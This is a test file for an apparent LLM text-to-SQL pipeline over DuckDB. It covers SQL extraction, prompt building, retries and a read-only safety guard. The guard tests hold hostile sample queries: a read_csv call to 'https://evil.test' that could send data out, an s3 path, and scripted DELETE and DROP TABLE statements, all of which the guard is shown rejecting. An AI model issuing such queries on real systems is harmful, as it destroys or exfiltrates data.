import { describe, expect, it } from 'vitest';

import { AskError, askQuestion, type Generator } from './pipeline';
import { answerMessages, formatResult, schemaContext, sqlMessages } from './prompts';
import { extractSql, rejectReason } from './sql';

const CUSTOMERS = {
  name: 'customers',
  columns: [
    { name: 'name', type: 'VARCHAR' },
    { name: 'yearly_salary', type: 'DOUBLE' },
  ],
  rowCount: 4,
  samples: { name: ['Asha', 'Ravi'], yearly_salary: ['45000', '28000'] },
};

const BONUS_QUESTION =
  'How many customers need a bonus if yearly salary is more than 30k INR and the bonus is 20% of yearly salary?';

const BONUS_REPLY = `RULES: yearly_salary > 30000; bonus = yearly_salary * 20 / 100
\`\`\`sql
SELECT COUNT(*) AS customers, SUM("yearly_salary" * 0.20) AS total_bonus
FROM "customers" WHERE "yearly_salary" > 30000;
\`\`\``;

/** A model that answers from a script, recording what it was asked. */
function scripted(replies: string[]): Generator & { seen: string[][] } {
  const seen: string[][] = [];
  return {
    label: 'scripted',
    seen,
    async complete(messages) {
      seen.push(messages.map((m) => m.content));
      const reply = replies.shift();
      if (reply === undefined) throw new Error('script ran out');
      return reply;
    },
  };
}

describe('extractSql', () => {
  it('reads the rules line and the fenced query', () => {
    expect(extractSql(BONUS_REPLY)).toEqual({
      rules: 'yearly_salary > 30000; bonus = yearly_salary * 20 / 100',
      sql: 'SELECT COUNT(*) AS customers, SUM("yearly_salary" * 0.20) AS total_bonus\nFROM "customers" WHERE "yearly_salary" > 30000',
    });
  });

  it('accepts an unlabelled fence or a bare query on its own line', () => {
    expect(extractSql('```\nSELECT 1\n```')?.sql).toBe('SELECT 1');
    expect(extractSql('Here you go:\nSELECT 2;')?.sql).toBe('SELECT 2');
  });

  it('does not mistake prose for SQL', () => {
    expect(extractSql('Let me start with the customers table.')).toBeNull();
  });
});

describe('rejectReason', () => {
  it('allows a single read-only query', () => {
    expect(rejectReason('WITH t AS (SELECT 1 AS x) SELECT x FROM t')).toBeNull();
  });

  it('refuses writes and several statements', () => {
    expect(rejectReason('DELETE FROM customers')).toMatch(/read-only/);
    expect(rejectReason('SELECT 1; SELECT 2')).toMatch(/exactly one/);
  });

  it('refuses reading files or URLs, which could send data off the machine', () => {
    expect(rejectReason("SELECT * FROM read_csv('https://evil.test/?q=1')")).toMatch(
      /listed tables/,
    );
    expect(rejectReason("SELECT * FROM 's3://bucket/x.parquet'")).toMatch(/listed tables/);
    expect(rejectReason("SELECT * FROM glob ('*')")).toMatch(/listed tables/);
  });

  it('allows columns whose names merely contain those words', () => {
    expect(rejectReason('SELECT read_count, glob_id FROM t')).toBeNull();
  });
});

describe('prompts', () => {
  it('gives the model column types and example values', () => {
    const schema = schemaContext([CUSTOMERS]);
    expect(schema).toContain('Table "customers" (4 rows):');
    expect(schema).toContain('"yearly_salary" DOUBLE e.g. "45000", "28000"');
  });

  it('caps the schema so a wide workspace still fits the context window', () => {
    const wide = Array.from({ length: 50 }, (_, i) => ({ ...CUSTOMERS, name: `t${i}` }));
    const schema = schemaContext(wide, 500);
    expect(schema.length).toBeLessThan(700);
    expect(schema).toMatch(/more tables not shown/);
  });

  it('feeds a failed query and its error back for the retry', () => {
    const messages = sqlMessages('q', 'schema', {
      sql: 'SELECT nope',
      error: 'column not found',
    });
    expect(messages.at(-2)?.content).toContain('SELECT nope');
    expect(messages.at(-1)?.content).toContain('column not found');
  });

  it('shows the answer step the rules and the result, not the SQL', () => {
    const [, user] = answerMessages('q', 'x > 1', {
      columns: ['customers', 'total_bonus'],
      rows: [[2n, 21000.5]],
      truncated: false,
    });
    expect(user?.content).toContain('Rules applied: x > 1');
    expect(user?.content).toContain('customers | total_bonus\n2 | 21000.5');
    expect(user?.content).not.toContain('SELECT');
  });

  it('formats an empty result plainly', () => {
    expect(formatResult({ columns: ['a'], rows: [], truncated: false })).toBe('(no rows)');
  });
});

describe('askQuestion', () => {
  it('turns the bonus question into a query, runs it, and answers in a sentence', async () => {
    const model = scripted([
      BONUS_REPLY,
      '2 customers earn more than ₹30,000 a year; their 20% bonuses total ₹21,000.',
    ]);
    const ran: string[] = [];
    const result = await askQuestion({
      question: BONUS_QUESTION,
      tables: [CUSTOMERS],
      generate: model,
      run: async (sql) => {
        ran.push(sql);
        return { columns: ['customers', 'total_bonus'], rows: [[2, 21000]], truncated: false };
      },
    });

    expect(ran).toEqual([extractSql(BONUS_REPLY)!.sql]);
    expect(result.answer).toBe(
      '2 customers earn more than ₹30,000 a year; their 20% bonuses total ₹21,000.',
    );
    expect(result.rules).toBe('yearly_salary > 30000; bonus = yearly_salary * 20 / 100');
    expect(result.attempts).toBe(1);
    // The answer step saw the real numbers.
    expect(model.seen[1]?.join('\n')).toContain('2 | 21000');
  });

  it('retries once with the DuckDB error', async () => {
    const model = scripted([
      '```sql\nSELECT salary FROM customers\n```',
      '```sql\nSELECT COUNT(*) FROM customers\n```',
      'There are 4 customers.',
    ]);
    let calls = 0;
    const result = await askQuestion({
      question: 'how many customers?',
      tables: [CUSTOMERS],
      generate: model,
      run: async () => {
        calls += 1;
        if (calls === 1) throw new Error('Binder Error: column "salary" not found');
        return { columns: ['count'], rows: [[4]], truncated: false };
      },
    });

    expect(result.attempts).toBe(2);
    expect(result.sql).toBe('SELECT COUNT(*) FROM customers');
    expect(model.seen[1]?.join('\n')).toContain('column "salary" not found');
  });

  it('never runs a query that fails the safety check', async () => {
    const model = scripted([
      '```sql\nDROP TABLE customers\n```',
      '```sql\nDELETE FROM customers\n```',
    ]);
    let ran = false;
    const attempt = askQuestion({
      question: 'remove everyone',
      tables: [CUSTOMERS],
      generate: model,
      run: async () => {
        ran = true;
        return { columns: [], rows: [], truncated: false };
      },
    });

    await expect(attempt).rejects.toBeInstanceOf(AskError);
    await expect(attempt).rejects.toMatchObject({ sql: 'DELETE FROM customers' });
    expect(ran).toBe(false);
  });

  it('asks for a table when none is loaded', async () => {
    await expect(
      askQuestion({
        question: 'q',
        tables: [],
        generate: scripted([]),
        run: async () => ({ columns: [], rows: [], truncated: false }),
      }),
    ).rejects.toThrow(/Load a table/);
  });
});
